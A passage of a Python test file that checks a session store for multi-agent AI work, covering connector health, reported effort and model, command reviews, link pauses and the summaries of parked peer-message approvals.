            ROOT, (_reading("zeta", "pending", 2.0), _reading("slack", "connected", 2.0)), 2.0
        ),
        now=2.0,
    )

    snap = store.snapshot()
    assert snap.nodes[CHILD].connectors == ()
    assert [h.name for h in snap.nodes[ROOT].connectors] == ["slack", "zeta"]


def test_a_call_outcome_is_the_connectors_last_call_and_touches_no_reading() -> None:
    store = _health_store()
    store.apply(ConnectorsPolled(ROOT, (_reading("slack", "connected", 1.0),), 1.0), now=1.0)
    failed = ConnectorCall("slack", False, "upstream 503", 2.0)

    store.apply(ConnectorCallEnded(CHILD, failed), now=2.0)

    slack = _health(store)["slack"]
    assert slack.last_call == failed and slack.connected and slack.down_since is None
    # The two signals never touch: a later reading keeps the call.
    store.apply(ConnectorsPolled(ROOT, (_reading("slack", "failed", 3.0),), 3.0), now=3.0)
    assert _health(store)["slack"].last_call == failed
    # A call to a connector no read has named yet is held with no reading.
    other = ConnectorCall("jira", True, None, 4.0)
    store.apply(ConnectorCallEnded(ROOT, other), now=4.0)
    assert _health(store)["jira"] == ConnectorHealth("jira", last_call=other)


def test_health_for_a_session_the_store_does_not_hold_changes_nothing() -> None:
    store = _health_store()
    before = store.snapshot()
    store.apply(ConnectorsPolled(OTHER, (_reading("slack", "connected", 1.0),), 1.0), now=1.0)
    store.apply(ConnectorCallEnded(OTHER, ConnectorCall("slack", True, None, 1.0)), now=1.0)
    assert store.snapshot().nodes == before.nodes


# -- the effort a node's calls ran at -----------------------------------------------


def test_an_applied_effort_lands_on_its_node_and_a_repeat_changes_nothing() -> None:
    store = _health_store()
    store.apply(EffortApplied(CHILD, "medium"), now=1.0)
    snap = store.snapshot()
    assert snap.nodes[CHILD].effort_applied == "medium"
    assert snap.nodes[ROOT].effort_applied is None
    # What was asked is not touched: the two are different statements.
    assert snap.nodes[CHILD].effort is None

    store.apply(EffortApplied(CHILD, "medium"), now=2.0)
    assert store.snapshot() is snap
    store.apply(EffortApplied(OTHER, "high"), now=3.0)
    assert store.snapshot() is snap


# -- the model a node's messages were reported under (eff-6b) -------------------------


def test_a_reported_model_lands_on_its_node_beside_the_one_asked_and_a_repeat_changes_nothing() -> (
    None
):
    store = _health_store()
    asked = store.snapshot().nodes[CHILD].model
    store.apply(ModelReported(CHILD, "claude-opus-5-5"), now=1.0)
    snap = store.snapshot()
    assert snap.nodes[CHILD].model_reported == "claude-opus-5-5"
    assert snap.nodes[ROOT].model_reported is None
    # What was asked is not touched: the two are different statements.
    assert snap.nodes[CHILD].model == asked

    store.apply(ModelReported(CHILD, "claude-opus-5-5"), now=2.0)
    assert store.snapshot() is snap
    store.apply(ModelReported(CHILD, ""), now=2.0)
    assert store.snapshot() is snap
    store.apply(ModelReported(OTHER, "claude-opus-5-5"), now=3.0)
    assert store.snapshot() is snap

    store.apply(ModelReported(CHILD, "claude-sonnet-5"), now=4.0)
    assert store.snapshot().nodes[CHILD].model_reported == "claude-sonnet-5"


# -- a command's reviews ------------------------------------------------------------


def test_a_review_is_kept_on_its_command_once_per_reviewer_and_changes_nothing_else() -> None:
    from pptmstr.command import Command
    from pptmstr.effects import CommandSettled
    from pptmstr.intents import CommandReviewed
    from pptmstr.model import CommandRefusal

    cid = "cmd-20261120T120000Z-0123456789ab"
    asked = Command(id=cid, asker=CHILD, asked="make", reason="r", expects="e", asked_at=1.0)
    snap = dataclasses.replace(_one_node(), commands={cid: asked})

    def review(node: NodeId, finding: str = "it runs make") -> tuple[Snapshot, object]:
        after, effects = _apply(snap, CommandReviewed(node, cid, "lead", finding, "rq", 2.0), 2.0)
        (settled,) = [e for e in effects if isinstance(e, CommandSettled)]
        return after, settled.refusal

    after, refusal = review(ROOT)
    assert refusal is None
    held = after.commands[cid]
    assert [(r.reviewer, r.finding) for r in held.reviews] == [(ROOT, "it runs make")]
    assert dataclasses.replace(held, reviews=()) == asked

    assert review(CHILD)[1] is CommandRefusal.OWN_COMMAND
    assert review(OTHER)[1] is CommandRefusal.NOT_IN_SESSION
    assert review(ROOT, " ")[1] is not None
    snap = after
    assert review(ROOT, "again")[1] is CommandRefusal.ALREADY_REVIEWED


# -- a pause's refusals the store makes alone ------------------------------------------
#
# The pause arms' other refusals are tested where pause-2 built them
# (tests/test_peer_tools.py: a worker, a lead not on the link, an unheld or closed
# link, a blank or overlong trigger, an endless check-in, each way a pause does not
# fit its link, a lift by nobody on it and one with no pause in force). These are
# the conditions no test reached.


def _paused_store_link() -> Snapshot:
    from pptmstr.intents import ChannelLinked

    snap = Snapshot.empty()
    for intent in (
        spawn(ROOT),
        spawn(OTHER),
        ChannelLinked("k1", "brand", frozenset({ROOT[0], OTHER[0]}), "c", 1.0),
    ):
        snap, _ = _apply(snap, intent, 1.0)
    assert snap.channels["k1"].live
    return snap


def _pause_of(**changed: Any) -> LinkPaused:
    made = LinkPaused("k1", OTHER[0], "the PR merges", ROOT[0], 2_000_000_000.0, "", 2.0, ROOT)
    return dataclasses.replace(made, **changed)


def test_a_pause_as_the_store_takes_it() -> None:
    """The baseline the refusals below differ from by one field each."""
    after, effects = _apply(_paused_store_link(), _pause_of(), 2.0)
    assert effects == () and after.pause_on("k1") is not None


@pytest.mark.parametrize(
    "changed",
    [
        {"left_behind": "x" * (MAX_PAUSE_TEXT_CHARS + 1)},
        {"at": float("inf")},
        {"at": float("nan")},
        {"check_in": float("nan")},
    ],
    ids=["left-behind-too-long", "endless-at", "nan-at", "nan-check-in"],
)
def test_a_pause_the_store_refuses_alone_changes_nothing(changed: dict[str, Any]) -> None:
    before = _paused_store_link()
    after, effects = _apply(before, _pause_of(**changed), 2.0)
    assert after is before and effects == ()


def test_a_left_behind_at_the_bound_is_taken() -> None:
    held = _pause_of(left_behind="x" * MAX_PAUSE_TEXT_CHARS)
    after, _ = _apply(_paused_store_link(), held, 2.0)
    pause = after.pause_on("k1")
    assert pause is not None and len(pause.left_behind) == MAX_PAUSE_TEXT_CHARS


@pytest.mark.parametrize(
    "lift",
    [
        LinkPauseLifted("k1", float("inf"), OTHER),
        LinkPauseLifted("k1", float("nan")),
        LinkPauseLifted("k-none", 3.0, ROOT),
    ],
    ids=["endless-at", "nan-at-by-the-operator", "unheld-link"],
)
def test_a_lift_the_store_refuses_alone_changes_nothing(lift: LinkPauseLifted) -> None:
    paused, _ = _apply(_paused_store_link(), _pause_of(), 2.0)
    assert paused.pause_on("k1") is not None
    after, effects = _apply(paused, lift, 3.0)
    assert after is paused and effects == ()


# -- a parked call's row against the link that is made after it parks -------------------


@pytest.mark.parametrize(
    ("in_force_from", "refused"),
    [(1.0, False), (None, True)],
    ids=["launch-link-in-force-before-the-call", "link-form-link-dated-now"],
)
def test_a_parked_send_row_says_what_peer_sent_will_do_on_a_new_link(
    in_force_from: float | None, refused: bool
) -> None:
    """
    A send parked at 2.0 and a link applied at 3.0. A launch's link is dated
    from ``in_force_from`` (1.0), before the call, so ``PeerSent`` delivers it
    and the row names the lead; a link-form link is dated from its apply, after
    the call, so ``PeerSent`` refuses it and the row says so. The row and the
    settlement are read off the same snapshot, so they agree.
    """
    from pptmstr.channels.records import PeerRefusal
    from pptmstr.effects import PeerSettled

    call = PendingApproval(
        id="p1",
        node=ROOT,
        tool_name="mcp__pptmstr__send_to_peer",
        tool_use_id="tu1",
        raw_args={"channel": "brand", "subject": "the hero image"},
        summary="as the driver had it",
        requested_at=2.0,
    )
    snap = Snapshot.empty()
    for intent in (spawn(ROOT), spawn(OTHER)):
        snap, _ = _apply(snap, intent, 0.0)
    snap, _ = _apply(snap, ApprovalRequested(ROOT, call), 2.0)
    members = frozenset({ROOT[0], OTHER[0]})
    snap, _ = _apply(
        snap, ChannelLinked("k1", "brand", members, "c", 3.0, in_force_from=in_force_from), 3.0
    )

    row = snap.nodes[ROOT].pending[0].summary
    assert ("will be refused: the link is newer than this call" in row) is refused
    assert ("session sess-2" in row) is not refused
    send = PeerSent(ROOT, "rq", "c-000000000002", "brand", "s", "b", 4.0, called_at=2.0)
    _, effects = _apply(snap, send, 4.0)
    settled, *_ = effects
    assert isinstance(settled, PeerSettled)
    assert settled.refusal is (PeerRefusal.LINKED_AFTER if refused else None)


_PEERS = frozenset({ROOT[0], OTHER[0]})


def _launch_link(at: float = 3.0) -> ChannelLinked:
    return ChannelLinked("k1", "brand", _PEERS, "c", at, in_force_from=1.0)


@pytest.mark.parametrize(
    "steps",
    [
        (_launch_link(),),
        (ChannelLinked("k1", "brand", _PEERS, "c", 3.0),),
        (_launch_link(), ChannelClosed("k1", 4.0)),
        (LinkSwept(Channel("k0", "brand", _PEERS, "c", 0.5, closed_at=1.0), frozenset()),),
        (
            ChannelsRestored(
                (Channel("k1", "brand", _PEERS, "c", 0.5),),
                messages=(_link_message("c-000000000001", ROOT[0], OTHER[0]),),
            ),
        ),
        (
            _launch_link(),
            PeerSent(ROOT, "rq", "c-000000000001", "brand", "s", "b", 4.0, called_at=3.5),
        ),
    ],
    ids=[
        "launch-link",
        "link-form-link",
        "closed",
        "swept",
        "restored-with-its-mail",
        "its-message-sent-after",
    ],
)
def test_every_parked_peer_row_is_what_the_snapshot_its_step_returns_composes(
    steps: tuple[Any, ...],
) -> None:
    """
    peer-rows-snap: whichever step changes a link or the messages, each parked
    row reads the same as one composed afresh against the snapshot that step
    returns -- its links, when each went live, its messages and its records.
    A row left as an earlier step composed it, or composed
    against a half-updated snapshot (a link's ``channel_since`` not yet on it,
    so ``linked_after`` reads it as never) differs from the fresh one.
    """
    from pptmstr.store.approvals import _peer_rows

    def parked(pid: str, tool: str, args: dict[str, Any]) -> PendingApproval:
        return PendingApproval(
            id=pid,
            node=ROOT,
            tool_name=f"mcp__pptmstr__{tool}",
            tool_use_id=f"tu-{pid}",
            raw_args=args,
            summary="as the driver had it",
            requested_at=2.0,
        )

    snap = Snapshot.empty()
    for intent in (spawn(ROOT), spawn(OTHER)):
        snap, _ = _apply(snap, intent, 0.0)
    for call in (
        parked("p1", "send_to_peer", {"channel": "brand", "subject": "the hero image"}),
        parked("p2", "withdraw_peer_message", {"message_id": "c-000000000001"}),
    ):
        snap, _ = _apply(snap, ApprovalRequested(ROOT, call), 2.0)
    for n, step in enumerate(steps):
        snap, _ = _apply(snap, step, 3.0 + n)

    rows = snap.nodes[ROOT].pending
    assert [p.summary for p in rows] != ["as the driver had it"] * 2
    fresh = _peer_rows(snap, dict(snap.nodes))[ROOT].pending
    assert [(p.summary, p.summary_peer) for p in rows] == [
        (p.summary, p.summary_peer) for p in fresh
    ]


def test_a_parked_withdrawal_stops_saying_no_such_message_once_the_message_is_sent() -> None:
    """
    rows-concerns: a withdrawal parked before the message it names is filed
    says it will be refused; the ``PeerSent`` that files the message changes
    no link, and the row then names the lead the message went to.
    """
    withdraw = PendingApproval(
        id="p1",
        node=ROOT,
        tool_name="mcp__pptmstr__withdraw_peer_message",
        tool_use_id="tu1",
        raw_args={"message_id": "c-000000000001"},
        summary="as the driver had it",
        requested_at=2.0,
    )
    snap = Snapshot.empty()
    for intent in (spawn(ROOT), spawn(OTHER)):
        snap, _ = _apply(snap, intent, 0.0)
    snap, _ = _apply(snap, _launch_link(1.0), 1.0)
    snap, _ = _apply(snap, ApprovalRequested(ROOT, withdraw), 2.0)
    refused = "will be refused: this lead sent no such message"
    assert refused in snap.nodes[ROOT].pending[0].summary

    send = PeerSent(ROOT, "rq", "c-000000000001", "brand", "s", "b", 3.0, called_at=3.0)
    snap, _ = _apply(snap, send, 3.0)
    assert "c-000000000001" in snap.concerns
    row = snap.nodes[ROOT].pending[0].summary
    assert refused not in row
    assert "session sess-2" in row


def test_a_message_filed_while_nothing_is_parked_composes_no_row(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    The recompose a message change asks for is skipped while nothing is
    parked, so a send costs no pass over the records then.
    """
    import pptmstr.store as store

    snap = Snapshot.empty()
    for intent in (spawn(ROOT), spawn(OTHER)):
        snap, _ = _apply(snap, intent, 0.0)
    snap, _ = _apply(snap, _launch_link(1.0), 1.0)
    calls: list[object] = []
    monkeypatch.setattr(store, "_peer_rows", lambda s, nodes: calls.append(s) or nodes)
    send = PeerSent(ROOT, "rq", "c-000000000001", "brand", "s", "b", 3.0, called_at=3.0)
    after, _ = _apply(snap, send, 3.0)
    assert "c-000000000001" in after.concerns
    assert calls == []
